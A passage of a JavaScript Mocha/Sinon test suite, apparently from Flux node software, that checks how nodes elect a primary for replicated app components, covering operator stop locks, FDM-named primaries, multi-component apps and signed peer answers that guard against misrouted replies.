        serviceHelperStub.resolves(fdmNoPrimary());
        axiosGetStub.resetBehavior();
        axiosGetStub.callsFake(peerAnswers({ held: [`flux${appName}`] }));

        await runPass();

        sinon.assert.calledOnce(releaseOperatorStart);
        expect(settled()).to.deep.equal([]);
      });

      it('logs a lock it could not lift when FDM names another node, and still stands by', async () => {
        const appName = 'opstartnamedpeerfails';
        releaseOperatorStart.rejects(new Error('no primary available'));
        const logError = sinon.stub(log, 'error');
        const runPass = electionFixture(appName, [PEER]);
        serviceHelperStub.resolves({ data: { status: 'success', data: { ips: ['192.168.1.90'] } } });

        await runPass();

        expect(linesMatching(logError, 'could not be lifted')).to.have.lengthOf(1);
        sinon.assert.calledOnce(primaryRole.holdAsStandby);
        expect(settled()).to.deep.equal([]);
      });

      it('lifts the lock before standing by when FDM names another node its primary', async () => {
        const appName = 'opstartnamedpeer';
        const runPass = electionFixture(appName, [PEER]);
        serviceHelperStub.resolves({ data: { status: 'success', data: { ips: ['192.168.1.90'] } } });

        await runPass();

        sinon.assert.notCalled(promote);
        sinon.assert.calledOnceWithExactly(releaseOperatorStart, appName);
        sinon.assert.callOrder(releaseOperatorStart, primaryRole.holdAsStandby);
        expect(settled()).to.deep.equal([{ identifier: appName, outcome: `FDM names ${PEER} its primary` }]);
      });

      it('lifts the lock when the previous primary runs it, and keeps it when the previous primary cannot be ruled out', async () => {
        const appName = 'opstartprevious';
        const lockState = appsRuntimeState.operatorStopState;
        const runPass = electionFixture(appName, [PEER]);
        // Cycle 1, before the stop: FDM names the peer, which this node records as
        // the previous primary.
        lockState.resolves(UNLOCKED);
        serviceHelperStub.resolves({ data: { status: 'success', data: { ips: ['192.168.1.90'] } } });
        await runPass();

        // The peer cannot be read, and its sync connection here is still live.
        lockState.resolves(START_REQUESTED);
        serviceHelperStub.resolves(fdmNoPrimary());
        axiosGetStub.resetBehavior();
        axiosGetStub.rejects(new Error('previous primary unreachable'));
        peerSyncthingSays(PEER, 'valid');
        await runPass();
        sinon.assert.notCalled(releaseOperatorStart);

        // The peer answers that it runs it.
        axiosGetStub.resetBehavior();
        axiosGetStub.callsFake(peerAnswers({ held: [`flux${appName}`] }));
        await runPass();

        sinon.assert.notCalled(promote);
        sinon.assert.calledOnceWithExactly(releaseOperatorStart, appName);
        expect(settled()).to.deep.equal([{ identifier: appName, outcome: 'the previous primary runs it' }]);
      });

      it('keeps the lock when a peer cannot be ruled out', async () => {
        const appName = 'opstartunknown';
        const runPass = electionFixture(appName, [PEER]);
        serviceHelperStub.resolves(fdmNoPrimary());
        axiosGetStub.resetBehavior();
        axiosGetStub.rejects(new Error('peer unreachable'));
        peerSyncthingSays(PEER, 'valid');

        await runPass();

        sinon.assert.notCalled(promote);
        sinon.assert.notCalled(releaseOperatorStart);
      });

      it('keeps the lock when FDM does not answer', async () => {
        const appName = 'opstartnofdm';
        sinon.stub(log, 'warn');
        const runPass = electionFixture(appName, [PEER]);
        serviceHelperStub.rejects(new Error('connect ECONNREFUSED 10.0.0.1:16130'));

        await runPass();

        sinon.assert.notCalled(releaseOperatorStart);
      });

      it('starts nothing when the owner stopped it again after the pass read the lock', async () => {
        const appName = 'opstartrestoppedmidpass';
        appsRuntimeState.operatorStopState.onFirstCall().resolves(START_REQUESTED);
        appsRuntimeState.operatorStopState.resolves(LOCKED);
        const runPass = electionFixture(appName, [PEER]);
        serviceHelperStub.resolves(fdmNoPrimary());
        axiosGetStub.resetBehavior();
        axiosGetStub.callsFake(peerAnswers({ held: [] }));

        await runPass();

        sinon.assert.calledOnce(applyIntent);
        sinon.assert.notCalled(promote);
        sinon.assert.notCalled(releaseOperatorStart);
      });

      it('lifts the lock of a component already becoming the primary here', async () => {
        const appName = 'opstartalreadypromoting';
        promote.callsFake((identifier, appId) => {
          primaryRoleChanges.set(identifier, { state: 'promoting', appId });
          return false;
        });
        const runPass = electionFixture(appName, [PEER]);
        serviceHelperStub.resolves(fdmNoPrimary());
        axiosGetStub.resetBehavior();
        axiosGetStub.callsFake(peerAnswers({ held: [] }));

        await runPass();

        sinon.assert.calledOnceWithExactly(releaseOperatorStart, appName);
      });

      it('keeps the lock when the start does not begin', async () => {
        const appName = 'opstartinflight';
        promote.returns(false);
        const runPass = electionFixture(appName, [PEER]);
        serviceHelperStub.resolves(fdmNoPrimary());
        axiosGetStub.resetBehavior();
        axiosGetStub.callsFake(peerAnswers({ held: [] }));

        await runPass();

        sinon.assert.calledOnce(promote);
        sinon.assert.notCalled(releaseOperatorStart);
      });

      it('announces nothing when the lock was not lifted, so a stop given since is not reported as released', async () => {
        const appName = 'opstartrestopped';
        releaseOperatorStart.resolves(false);
        const runPass = electionFixture(appName, [PEER]);
        serviceHelperStub.resolves(fdmNoPrimary());
        axiosGetStub.resetBehavior();
        axiosGetStub.callsFake(peerAnswers({ held: [] }));

        await runPass();

        sinon.assert.calledOnce(releaseOperatorStart);
        expect(settled()).to.deep.equal([]);
      });

      it('logs a lock it could not lift and carries on with the pass', async () => {
        const appName = 'opstartwritefails';
        releaseOperatorStart.rejects(new Error('no primary available'));
        const logError = sinon.stub(log, 'error');
        const logInfo = sinon.stub(log, 'info');
        const runPass = electionFixture(appName, [PEER]);
        serviceHelperStub.resolves(fdmNoPrimary());
        axiosGetStub.resetBehavior();
        axiosGetStub.callsFake(peerAnswers({ held: [] }));

        await runPass();

        expect(linesMatching(logError, 'could not be lifted')).to.have.lengthOf(1);
        expect(linesMatching(logInfo, 'starting docker component')).to.have.lengthOf(1);
        expect(settled()).to.deep.equal([]);
      });

      it('lifts nothing for a component whose lock was never asked to lift', async () => {
        const appName = 'opstartlocked';
        appsRuntimeState.operatorStopState.resolves(LOCKED);
        const runPass = electionFixture(appName, [PEER]);

        await runPass();

        expect(serviceHelperStub.called, 'the election reached FDM for a locked component').to.be.false;
        sinon.assert.notCalled(releaseOperatorStart);
      });

      it('lifts nothing for a start that was not waiting on the election', async () => {
        const appName = 'opstartunlocked';
        appsRuntimeState.operatorStopState.resolves(UNLOCKED);
        const runPass = electionFixture(appName, [PEER]);
        serviceHelperStub.resolves(fdmNoPrimary());
        axiosGetStub.resetBehavior();
        axiosGetStub.callsFake(peerAnswers({ held: [] }));

        await runPass();

        sinon.assert.calledOnce(promote);
        sinon.assert.notCalled(releaseOperatorStart);
        sinon.assert.notCalled(applyIntent);
      });
    });

    it('lets a stopped last-primary be elected again by clearing its own stale record', async () => {
      const appName = 'lastprimaryapp';
      sinon.stub(appsRuntimeState, 'operatorStopState').resolves(UNLOCKED);
      const logInfo = sinon.stub(log, 'info');
      const runPass = electionFixture(appName, ['192.168.1.90:16127']);
      // The peer answers and holds nothing. Left unreachable it would hold the
      // start on its own, and this test would pass or fail on the peer probe
      // rather than on the eviction it is about.
      axiosGetStub.resetBehavior();
      axiosGetStub.callsFake(peerAnswers({ held: [] }));

      // Cycle 1: FDM names THIS node as primary, so the node records itself.
      serviceHelperStub.resetBehavior();
      serviceHelperStub.resolves({ data: { status: 'success', data: { ips: ['192.168.1.5'] } } });
      await runPass();

      // Judge only what the SECOND cycle does - cycle 1 legitimately starts the app
      // (FDM named this node), and crediting that start to the eviction would make
      // this test pass with the fix removed.
      logInfo.resetHistory();

      // Cycle 2: the app has been stopped and FDM no longer names a primary. The
      // node is index 0 and remembers ITSELF, which disqualifies it from both the
      // no-history start and the previous-primary branch. Without the eviction it
      // logs "conditions not met" forever and the app never returns.
      serviceHelperStub.resetBehavior();
      serviceHelperStub.resolves(fdmNoPrimary());
      await runPass();

      expect(linesMatching(logInfo, 'cleared this node\'s own stale primary record')).to.have.lengthOf(1);
      expect(linesMatching(logInfo, 'starting docker component')).to.have.lengthOf(1);
      expect(linesMatching(logInfo, 'conditions not met')).to.have.lengthOf(0);
    });

    // FDM names a node that runs the component, and also, while nothing runs it
    // anywhere, one that only holds it. Neither is a clearance on its own.
    describe('FDM naming a primary', () => {
      const PEER = '192.168.1.90:16127';
      const namesThisNode = { data: { status: 'success', data: { ips: ['192.168.1.5'] } } };
      const namesPeer = { data: { status: 'success', data: { ips: ['192.168.1.90'] } } };
      let standDown;
      let holdAsStandby;
      let promote;

      beforeEach(() => {
        sinon.stub(appsRuntimeState, 'operatorStopState').resolves(UNLOCKED);
        standDown = sinon.stub(primaryRole, 'standDown').returns(true);
        holdAsStandby = sinon.stub(primaryRole, 'holdAsStandby').resolves();
        promote = sinon.stub(primaryRole, 'promote').returns(true);
      });

      afterEach(() => {
        primaryRoleChanges.promotingIdentifiers().forEach((identifier) => primaryRoleChanges.end(identifier, primaryRoleChanges.get(identifier)));
      });

      const peerSignsHolding = ({ held, decided }) => peerIdentityService.askSigned.withArgs(PEER).resolves({
        verdict: peerIdentityService.IdentityVerdict.VERIFIED,
        answer: { held, decided, purpose: peerIdentityService.AnswerPurpose.HELD_COMPONENTS },
      });
      const becoming = (appName) => primaryRoleChanges.set(appName, { state: 'promoting', appId: `flux${appName}` });

      describe('this node', () => {
        it('does not start when another holder holds the component', async () => {
          const appName = 'namedheldelsewhere';
          const count = sinon.stub(fluxEventBus, 'count');
          const runPass = electionFixture(appName, [PEER]);
          serviceHelperStub.resolves(namesThisNode);
          peerSignsHolding({ held: [`flux${appName}`], decided: [`flux${appName}`] });

          await runPass();

          sinon.assert.notCalled(promote);
          sinon.assert.calledWith(count, 'masterSlave:decision', appName, 'namedButHeldElsewhere');
        });

        it('starts when another holder cannot be ruled out', async () => {
          const appName = 'namedunknownelsewhere';
          const runPass = electionFixture(appName, [PEER]);
          serviceHelperStub.resolves(namesThisNode);
          axiosGetStub.resetBehavior();
          axiosGetStub.callsFake(peerAnswers({ held: null }));
          peerIdentityService.askSigned.withArgs(PEER).resolves({
            verdict: peerIdentityService.IdentityVerdict.MISROUTED, answeredAs: 'someone else',
          });

          await runPass();

          sinon.assert.calledOnceWithExactly(promote, appName, `flux${appName}`);
        });

        it('starts when no other holder holds the component', async () => {
          const appName = 'namedfreeelsewhere';
          const runPass = electionFixture(appName, [PEER]);
          serviceHelperStub.resolves(namesThisNode);
          peerSignsHolding({ held: [], decided: [] });

          await runPass();

          sinon.assert.calledOnceWithExactly(promote, appName, `flux${appName}`);
        });

        it('asks no other holder while it is already becoming the primary', async () => {
          const appName = 'namedwhilebecoming';
          const runPass = electionFixture(appName, [PEER]);
          serviceHelperStub.resolves(namesThisNode);
          becoming(appName);

          await runPass();

          sinon.assert.neverCalledWith(peerIdentityService.askSigned, PEER);
        });
      });

      describe('another node, while this one is becoming the primary', () => {
        it('keeps the promotion when the named node signs that it has not decided it holds the component', async () => {
          const appName = 'namedundecided';
          const count = sinon.stub(fluxEventBus, 'count');
          const runPass = electionFixture(appName, [PEER]);
          serviceHelperStub.resolves(namesPeer);
          becoming(appName);
          peerSignsHolding({ held: [`flux${appName}`], decided: [] });

          await runPass();

          sinon.assert.notCalled(standDown);
          sinon.assert.notCalled(holdAsStandby);
          sinon.assert.calledWith(count, 'masterSlave:decision', appName, 'peerUndecided');
        });

        it('keeps the promotion when the named node signs that it holds nothing', async () => {
          const appName = 'namedholdsnothing';
          const runPass = electionFixture(appName, [PEER]);
          serviceHelperStub.resolves(namesPeer);
          becoming(appName);
          peerSignsHolding({ held: [], decided: [] });

          await runPass();

          sinon.assert.notCalled(standDown);
        });

        it('stands down when the named node signs that it has decided it holds the component', async () => {
          const appName = 'nameddecided';
          const runPass = electionFixture(appName, [PEER]);
          serviceHelperStub.resolves(namesPeer);
          becoming(appName);
          peerSignsHolding({ held: [`flux${appName}`], decided: [`flux${appName}`] });

          await runPass();

          sinon.assert.calledOnceWithExactly(standDown, appName, `flux${appName}`, { running: false });
        });

        it('stands down when the named node signs an answer that does not say what it decided', async () => {
          const appName = 'namednodecidedlist';
          const runPass = electionFixture(appName, [PEER]);
          serviceHelperStub.resolves(namesPeer);
          becoming(appName);
          peerSignsHolding({ held: [`flux${appName}`] });

          await runPass();

          sinon.assert.calledOnce(standDown);
        });

        it('stands down when the named node cannot prove who it is', async () => {
          const appName = 'namedunproven';
          const runPass = electionFixture(appName, [PEER]);
          serviceHelperStub.resolves(namesPeer);
          becoming(appName);

          await runPass();

          sinon.assert.calledOnce(standDown);
        });
      });

      it('keeps a component committed here when the named node signs that it has not decided it holds it', async () => {
        const appName = 'namedundecidedcommitted';
        const runPass = electionFixture(appName, [PEER]);
        serviceHelperStub.resolves(namesPeer);
        sinon.stub(appReconciler, 'committedIdentifiers').returns([appName]);
        peerSignsHolding({ held: [`flux${appName}`], decided: [] });

        await runPass();

        sinon.assert.notCalled(standDown);
      });

      it('asks nothing of the named node when this one holds the component by nothing, and holds as a standby', async () => {
        const appName = 'namedstandby';
        const runPass = electionFixture(appName, [PEER]);
        serviceHelperStub.resolves(namesPeer);
        standDown.returns(false);
        peerSignsHolding({ held: [`flux${appName}`], decided: [] });

        await runPass();

        sinon.assert.neverCalledWith(peerIdentityService.askSigned, PEER);
        sinon.assert.calledOnce(standDown);
        sinon.assert.calledOnce(holdAsStandby);
      });
    });

    // An app with more than one g: component is elected as a whole: its primary
    // runs every one of them on one node, and every other holder runs none.
    describe('an app with more than one g: component', () => {
      const APP = 'twinapp';
      const DB = `db_${APP}`;
      const WEB = `web_${APP}`;
      const PEER = '192.168.1.90:16127';
      const namesThisNode = { data: { status: 'success', data: { ips: ['192.168.1.5'] } } };
      const namesPeer = { data: { status: 'success', data: { ips: ['192.168.1.90'] } } };
      let promote;
      let standDown;
      let holdAsStandby;
      let holdAsPrimary;
      let count;
      let logInfo;

      // db and web are elected; cache runs on every instance and is never the
      // election's. `running` and `ready` name components by their identifier.
      const twinFixture = ({ running = [], ready = [DB, WEB], peers = [PEER] } = {}) => {
        dockerServiceStub.callsFake((name) => `flux${name}`);
        const installedApps = sinon.stub().resolves({
          status: 'success',
          data: [{
            name: APP,
            version: 8,
            compose: [
              { name: 'db', containerData: 'g:/data' },
              { name: 'cache', containerData: '/cache' },
              { name: 'web', containerData: 'g:/srv' },
            ],
          }],
        });
        dockerRunning(running);
        ready.forEach((identifier) => globalState.receiveOnlySyncthingAppsCache.set(`flux${identifier}`, { restarted: true }));
        fluxNetworkHelperStub.resolves('192.168.1.5:16127');
        registryManagerStub.resolves([
          { name: APP, ip: '192.168.1.5:16127', runningSince: '2026-01-01T00:00:00.000Z' },
          ...peers.map((ip, n) => ({ name: APP, ip, runningSince: `2026-01-01T00:0${n + 1}:00.000Z` })),
        ]);
        // no folder sends here, so a copy is ready only when its mark says so
        syncthingServiceStub.resolves([]);
        let delayCalls = 0;
        serviceHelperDelayStub.resetBehavior();
        serviceHelperDelayStub.callsFake(async () => {
          delayCalls += 1;
          if (delayCalls === 1) {
            return undefined;
          }
          return new Promise(() => {});
        });
        return async () => {
          delayCalls = 0;
          await advancedWorkflows.masterSlaveApps(globalState, installedApps, https);
        };
      };
      const peersHold = (held) => {
        axiosGetStub.resetBehavior();
        axiosGetStub.callsFake(peerAnswers({ held }));
      };
      const promoted = () => promote.args.map(([identifier]) => identifier);

      beforeEach(() => {
        promote = sinon.stub(primaryRole, 'promote').returns(true);
        standDown = sinon.stub(primaryRole, 'standDown').returns(true);
        holdAsStandby = sinon.stub(primaryRole, 'holdAsStandby').resolves();
        holdAsPrimary = sinon.stub(primaryRole, 'holdAsPrimary').resolves();
        count = sinon.stub(fluxEventBus, 'count');
        logInfo = sinon.stub(log, 'info');
      });

      describe('with no primary named', () => {
        beforeEach(() => {
          serviceHelperStub.resolves(fdmNoPrimary());
        });

        it('starts every g: component, in compose order, and no other', async () => {
          sinon.stub(appsRuntimeState, 'operatorStopState').resolves(UNLOCKED);
          const runPass = twinFixture();
          peersHold([]);

          await runPass();

          expect(promoted()).to.deep.equal([DB, WEB]);
        });

        it('starts none while one component\'s copy is not ready', async () => {
          sinon.stub(appsRuntimeState, 'operatorStopState').resolves(UNLOCKED);
          const runPass = twinFixture({ ready: [DB] });
          peersHold([]);

          await runPass();

          sinon.assert.notCalled(promote);
          expect(linesMatching(logInfo, `not ready yet (no container, or syncthing not synced for ${WEB})`)).to.have.lengthOf(1);
        });

        // A peer running only the later component is the app's primary: starting
        // the anchor here would split the app across two nodes.
        it('starts none when a peer holds only a later g: component', async () => {
          sinon.stub(appsRuntimeState, 'operatorStopState').resolves(UNLOCKED);
          const runPass = twinFixture();
          peersHold([`flux${WEB}`]);

          await runPass();

          sinon.assert.notCalled(promote);
        });

        it('starts the component its operator did not stop, and leaves the stopped one down', async () => {
          sinon.stub(appsRuntimeState, 'operatorStopState').callsFake(async (identifier) => (identifier === WEB ? LOCKED : UNLOCKED));
          const runPass = twinFixture();
          peersHold([]);

          await runPass();

          expect(promoted()).to.deep.equal([DB]);
        });

        it('leaves the app out of the election while its operator has stopped every g: component', async () => {
          sinon.stub(appsRuntimeState, 'operatorStopState').resolves(LOCKED);
          const runPass = twinFixture();
          peersHold([]);

          await runPass();

          sinon.assert.notCalled(promote);
          sinon.assert.calledWith(count, 'masterSlave:decision', DB, 'operatorStopped');
        });

        describe('on a node that already runs one of them', () => {
          it('starts the other once its copy is ready and no peer holds the app', async () => {
            sinon.stub(appsRuntimeState, 'operatorStopState').resolves(UNLOCKED);
            const runPass = twinFixture({ running: [DB] });
            peersHold([]);

            await runPass();

            expect(promoted()).to.deep.equal([WEB]);
          });

          it('does not start the other beside a peer that holds the app', async () => {
            sinon.stub(appsRuntimeState, 'operatorStopState').resolves(UNLOCKED);
            const runPass = twinFixture({ running: [DB] });
            peersHold([`flux${WEB}`]);

            await runPass();

            sinon.assert.notCalled(promote);
          });

          // Canary for the test above: the same pass with the peer unreadable is
          // not a clearance either, while FDM names nobody.
          it('does not start the other beside a peer it cannot rule out', async () => {
            sinon.stub(appsRuntimeState, 'operatorStopState').resolves(UNLOCKED);
            const runPass = twinFixture({ running: [DB] });

            await runPass();

            sinon.assert.notCalled(promote);
          });
        });
      });

      describe('FDM naming this node', () => {
        beforeEach(() => {
          serviceHelperStub.resolves(namesThisNode);
        });

        it('keeps the running component sending and starts the one the spec added once its copy is ready', async () => {
          sinon.stub(appsRuntimeState, 'operatorStopState').resolves(UNLOCKED);
          const runPass = twinFixture({ running: [DB] });
          peersHold([]);

          await runPass();

          sinon.assert.calledOnceWithExactly(holdAsPrimary, DB, `flux${DB}`);
          expect(promoted()).to.deep.equal([WEB]);
        });

        it('waits for the missing component\'s copy to be ready', async () => {
          sinon.stub(appsRuntimeState, 'operatorStopState').resolves(UNLOCKED);
          const runPass = twinFixture({ running: [DB], ready: [DB] });
          peersHold([]);

          await runPass();

          sinon.assert.notCalled(promote);
          sinon.assert.calledWith(count, 'masterSlave:decision', DB, 'notReady');
        });

        it('takes the app over only once every copy is ready', async () => {
          sinon.stub(appsRuntimeState, 'operatorStopState').resolves(UNLOCKED);
          const runPass = twinFixture({ ready: [WEB] });
          peersHold([]);

          await runPass();

          sinon.assert.notCalled(promote);
        });

        it('does not take the app over while another holder holds any of it', async () => {
          sinon.stub(appsRuntimeState, 'operatorStopState').resolves(UNLOCKED);
          const runPass = twinFixture();
          peersHold([`flux${WEB}`]);

          await runPass();

          sinon.assert.notCalled(promote);
          sinon.assert.calledWith(count, 'masterSlave:decision', DB, 'namedButHeldElsewhere');
        });
      });

      describe('FDM naming another node', () => {
        beforeEach(() => {
          serviceHelperStub.resolves(namesPeer);
        });

        it('stands down every g: component it runs', async () => {
          sinon.stub(appsRuntimeState, 'operatorStopState').resolves(UNLOCKED);
          const runPass = twinFixture({ running: [DB, WEB] });

          await runPass();

          expect(standDown.args.map(([identifier]) => identifier)).to.deep.equal([DB, WEB]);
          sinon.assert.notCalled(promote);
        });

        // A component running here beside one that is not still makes this node
        // a holder of the app, and stands down with it.
        it('stands down a component that runs here even when the other does not', async () => {
          sinon.stub(appsRuntimeState, 'operatorStopState').resolves(UNLOCKED);
          standDown.callsFake((identifier, appId, { running }) => running);
          const runPass = twinFixture({ running: [WEB] });

          await runPass();

          sinon.assert.calledWith(standDown, WEB, `flux${WEB}`, { running: true });
          sinon.assert.calledOnceWithExactly(holdAsStandby, DB, `flux${DB}`, { othersHold: sinon.match.func });
        });

        it('leaves a component its operator stopped as its lock keeps it', async () => {
          sinon.stub(appsRuntimeState, 'operatorStopState').callsFake(async (identifier) => (identifier === WEB ? LOCKED : UNLOCKED));
          const runPass = twinFixture({ running: [DB] });

          await runPass();

          expect(standDown.args.map(([identifier]) => identifier)).to.deep.equal([DB]);
          sinon.assert.notCalled(holdAsStandby);
        });

        // The question a standby's paused folder asks, and the one the named node
        // is asked whether it has decided: both about the whole app.
        it('asks the other holders about every g: component of the app', async () => {
          sinon.stub(appsRuntimeState, 'operatorStopState').resolves(UNLOCKED);
          standDown.returns(false);
          const runPass = twinFixture();
          peersHold([`flux${WEB}`]);

          await runPass();
          const { othersHold } = holdAsStandby.firstCall.args[2];

          expect(await othersHold()).to.equal(PeerComponent.RUNNING);
        });
      });

      describe('started by its operator after a stop on this node as its primary', () => {
        beforeEach(() => {
          serviceHelperStub.resolves(fdmNoPrimary());
          sinon.stub(appsRuntimeState, 'operatorStopState').resolves(START_REQUESTED_AS_PRIMARY);
          sinon.stub(appsRuntimeState, 'releaseOperatorStart').resolves(true);
          sinon.stub(appReconciler, 'applyIntent').callsFake(async (id, mutate) => {
            await mutate();
            return true;
          });
          promote.callsFake((identifier, appId) => {
            primaryRoleChanges.set(identifier, { state: 'promoting', appId });
            return true;
          });
        });

        afterEach(() => {
          primaryRoleChanges.promotingIdentifiers().forEach((identifier) => primaryRoleChanges.end(identifier, primaryRoleChanges.get(identifier)));
        });

        it('resumes every g: component and lifts each one\'s lock', async () => {
          const runPass = twinFixture({ peers: [PEER] });
          peersHold([]);

          await runPass();

          expect(promoted()).to.deep.equal([DB, WEB]);
          sinon.assert.calledWith(appsRuntimeState.releaseOperatorStart, DB);
          sinon.assert.calledWith(appsRuntimeState.releaseOperatorStart, WEB);
        });

        // A peer that took the app over decides it for every component: each lock
        // is lifted, and none of them starts here.
        it('lifts each one\'s lock without starting it when a peer holds the app', async () => {
          const runPass = twinFixture({ peers: [PEER] });
          peersHold([`flux${WEB}`]);

          await runPass();

          sinon.assert.notCalled(promote);
          sinon.assert.calledWith(appsRuntimeState.releaseOperatorStart, DB);
          sinon.assert.calledWith(appsRuntimeState.releaseOperatorStart, WEB);
        });
      });
    });

    describe('isElectedPrimaryHere answers in three states', () => {
      // Finding 25 of the review: the true path had no coverage at all, and the
      // false path could not be told apart from "the election never ran". Each
      // test uses its own app name because the election tables are module state
      // that outlives a sinon restore.
      const runElection = async (appName, fdmResponse) => {
        sinon.stub(appsRuntimeState, 'operatorStopState').resolves(UNLOCKED);
        const runPass = electionFixture(appName, ['192.168.1.90:16127']);
        axiosGetStub.resetBehavior();
        axiosGetStub.callsFake(peerAnswers({ held: [] }));
        serviceHelperStub.resetBehavior();
        serviceHelperStub.resolves(fdmResponse);
        await runPass();
      };
      const namesThisNode = { data: { status: 'success', data: { ips: ['192.168.1.5'] } } };
      const namesAnotherNode = { data: { status: 'success', data: { ips: ['192.168.1.90'] } } };
      const namesNobody = { data: { status: 'success', data: { ips: [] } } };

      it('is true when the election named this node', async () => {
        await runElection('electedhereapp', namesThisNode);

        expect(advancedWorkflows.isElectedPrimaryHere('electedhereapp', '192.168.1.5:16127')).to.equal(true);
      });

      it('matches the <component>_<app> identifier that v4+ specs elect on', async () => {
        // The election keys a composed app on `<component>_<app>`, and the
        // lookup is asked for the bare app name. Nothing exercised the
        // endsWith half of that match before.
        sinon.stub(appsRuntimeState, 'operatorStopState').resolves(UNLOCKED);
        const runPass = electionFixture('composedapp', ['192.168.1.90:16127'], { componentName: 'server' });
        axiosGetStub.resetBehavior();
        axiosGetStub.callsFake(peerAnswers({ held: [] }));
        serviceHelperStub.resetBehavior();
        serviceHelperStub.resolves(namesThisNode);

        await runPass();

        expect(advancedWorkflows.isElectedPrimaryHere('composedapp', '192.168.1.5:16127')).to.equal(true);
      });

      it('is false when the election named a different node', async () => {
        await runElection('electedelsewhereapp', namesAnotherNode);

        expect(advancedWorkflows.isElectedPrimaryHere('electedelsewhereapp', '192.168.1.5:16127')).to.equal(false);
      });

      it('is null for an app the election has never reached', async () => {
        expect(advancedWorkflows.isElectedPrimaryHere('neverelectedapp', '192.168.1.5:16127')).to.equal(null);
      });

      it('is null when FDM answered but named nobody', async () => {
        // The ~110s registration lag: FDM reports no primary while an instance
        // is live, so on a node running the component this is "cannot say",
        // not "you are not it".
        await runElection('noprimaryyetapp', namesNobody);

        expect(advancedWorkflows.isElectedPrimaryHere('noprimaryyetapp', '192.168.1.5:16127')).to.equal(null);
      });

      it('goes null once the verdict is older than the election that refreshes it', async () => {
        // The election re-runs every masterSlaveIntervalMs. A verdict older
        // than a run of those cycles means it has stopped - which is what
        // happens while syncthing is unhealthy - and a stopped election must
        // not keep answering from its last known state.
        await runElection('staleverdictapp', namesThisNode);
        const aDayLater = Date.now() + (24 * 60 * 60 * 1000);

        expect(advancedWorkflows.isElectedPrimaryHere('staleverdictapp', '192.168.1.5:16127')).to.equal(true);
        expect(advancedWorkflows.isElectedPrimaryHere('staleverdictapp', '192.168.1.5:16127', aDayLater)).to.equal(null);
      });

      it('says so when no FDM region answered, instead of reading it as "no primary"', async () => {
        // The `if (!fdmOk)` guard was unreachable: getMasterIpFromFdm returned
        // fdmOk true on every path, so a total outage and an app with no
        // primary produced the same verdict and this warning never appeared.
        const logWarn = sinon.stub(log, 'warn');
        sinon.stub(appsRuntimeState, 'operatorStopState').resolves(UNLOCKED);
        const runPass = electionFixture('fdmdownapp', ['192.168.1.90:16127']);
        axiosGetStub.resetBehavior();
        axiosGetStub.callsFake(peerAnswers({ held: [] }));
        serviceHelperStub.resetBehavior();
        serviceHelperStub.rejects(new Error('getaddrinfo ENOTFOUND'));

        await runPass();

        expect(linesMatching(logWarn, 'All FDM services failed')).to.have.lengthOf(1);
        expect(advancedWorkflows.isElectedPrimaryHere('fdmdownapp', '192.168.1.5:16127')).to.equal(null);
      });
    });

    it('does not start at index 0 while a peer is already running the component', async () => {
      const appName = 'peerbusyapp';
      sinon.stub(appsRuntimeState, 'operatorStopState').resolves(UNLOCKED);
      const logInfo = sinon.stub(log, 'info');
      const runPass = electionFixture(appName, ['192.168.1.90:16127']);
      serviceHelperStub.resolves(fdmNoPrimary()); // FDM: no primary registered yet

      // the peer IS running it - FDM simply has not caught up yet
      axiosGetStub.resetBehavior();
      axiosGetStub.callsFake(peerAnswers({ held: [`flux${appName}`] }));

      await runPass();

      expect(linesMatching(logInfo, 'a peer is already running it')).to.have.lengthOf(1);
      expect(linesMatching(logInfo, 'starting docker component')).to.have.lengthOf(0);
    });

    it('starts at index 0 when no peer is running the component', async () => {
      const appName = 'peerfreeapp';
      sinon.stub(appsRuntimeState, 'operatorStopState').resolves(UNLOCKED);
      const logInfo = sinon.stub(log, 'info');
      const runPass = electionFixture(appName, ['192.168.1.90:16127']);
      serviceHelperStub.resolves(fdmNoPrimary());

      // peer answers, and is NOT running the component
      axiosGetStub.resetBehavior();
      axiosGetStub.callsFake(peerAnswers({ held: ['fluxsomethingelse'] }));

      await runPass();

      expect(linesMatching(logInfo, 'starting docker component')).to.have.lengthOf(1);
      expect(linesMatching(logInfo, 'a peer is already running it')).to.have.lengthOf(0);
    });

    // The palworld case. The peer at .90 is running the component; this node's
    // router hands every call for .90 to a machine beside it, which truthfully
    // is not. Taken as .90's answer, that is a clearance to start a second writer.
    it('does not start at index 0 when a call to the peer is answered by a different node', async () => {
      const appName = 'misroutedpeerapp';
      sinon.stub(appsRuntimeState, 'operatorStopState').resolves(UNLOCKED);
      const logInfo = sinon.stub(log, 'info');
      const runPass = electionFixture(appName, ['192.168.1.90:16127']);
      serviceHelperStub.resolves(fdmNoPrimary());
      peerIdentityService.askSigned.withArgs('192.168.1.90:16127')
        .resolves({ verdict: peerIdentityService.IdentityVerdict.MISROUTED, answeredAs: '192.168.1.5:16137' });

      // What answers at .90 holds nothing - it is not .90.
      axiosGetStub.resetBehavior();
      axiosGetStub.callsFake(peerAnswers({ held: ['fluxsomethingelse'] }));

      await runPass();

      expect(linesMatching(logInfo, 'starting docker component')).to.have.lengthOf(0);
      expect(linesMatching(logInfo, 'was answered by 192.168.1.5:16137')).to.have.lengthOf(1);
      expect(linesMatching(logInfo, 'could not be ruled out')).to.have.lengthOf(1);
    });

    it('does not ask a peer another node answered for what it runs', async () => {
      const appName = 'misroutedunaskedapp';
      sinon.stub(appsRuntimeState, 'operatorStopState').resolves(UNLOCKED);
      sinon.stub(log, 'info');
      const runPass = electionFixture(appName, ['192.168.1.90:16127']);
      serviceHelperStub.resolves(fdmNoPrimary());
      peerIdentityService.askSigned.withArgs('192.168.1.90:16127')
        .resolves({ verdict: peerIdentityService.IdentityVerdict.MISROUTED, answeredAs: '192.168.1.5:16137' });
      axiosGetStub.resetBehavior();
      axiosGetStub.callsFake(peerAnswers({ held: ['fluxsomethingelse'] }));

      await runPass();

      const peerQueries = axiosGetStub.getCalls().map((call) => call.args[0])
        .filter((url) => /192\.168\.1\.90:16127\/apps\/(heldcomponents|listrunningapps)/.test(url));
      expect(peerQueries).to.deep.equal([]);
    });

    // What the peer signed, over this call's challenge, for the question asked.
    const peerSigns = (held) => peerIdentityService.askSigned.withArgs('192.168.1.90:16127').resolves({
      verdict: peerIdentityService.IdentityVerdict.VERIFIED,
      answer: { held, purpose: peerIdentityService.AnswerPurpose.HELD_COMPONENTS },
    });

    it('still starts at index 0 when the peer signs that it does not hold the component', async () => {
      const appName = 'verifiedpeerapp';
      sinon.stub(appsRuntimeState, 'operatorStopState').resolves(UNLOCKED);
      const logInfo = sinon.stub(log, 'info');
      const runPass = electionFixture(appName, ['192.168.1.90:16127']);
      serviceHelperStub.resolves(fdmNoPrimary());
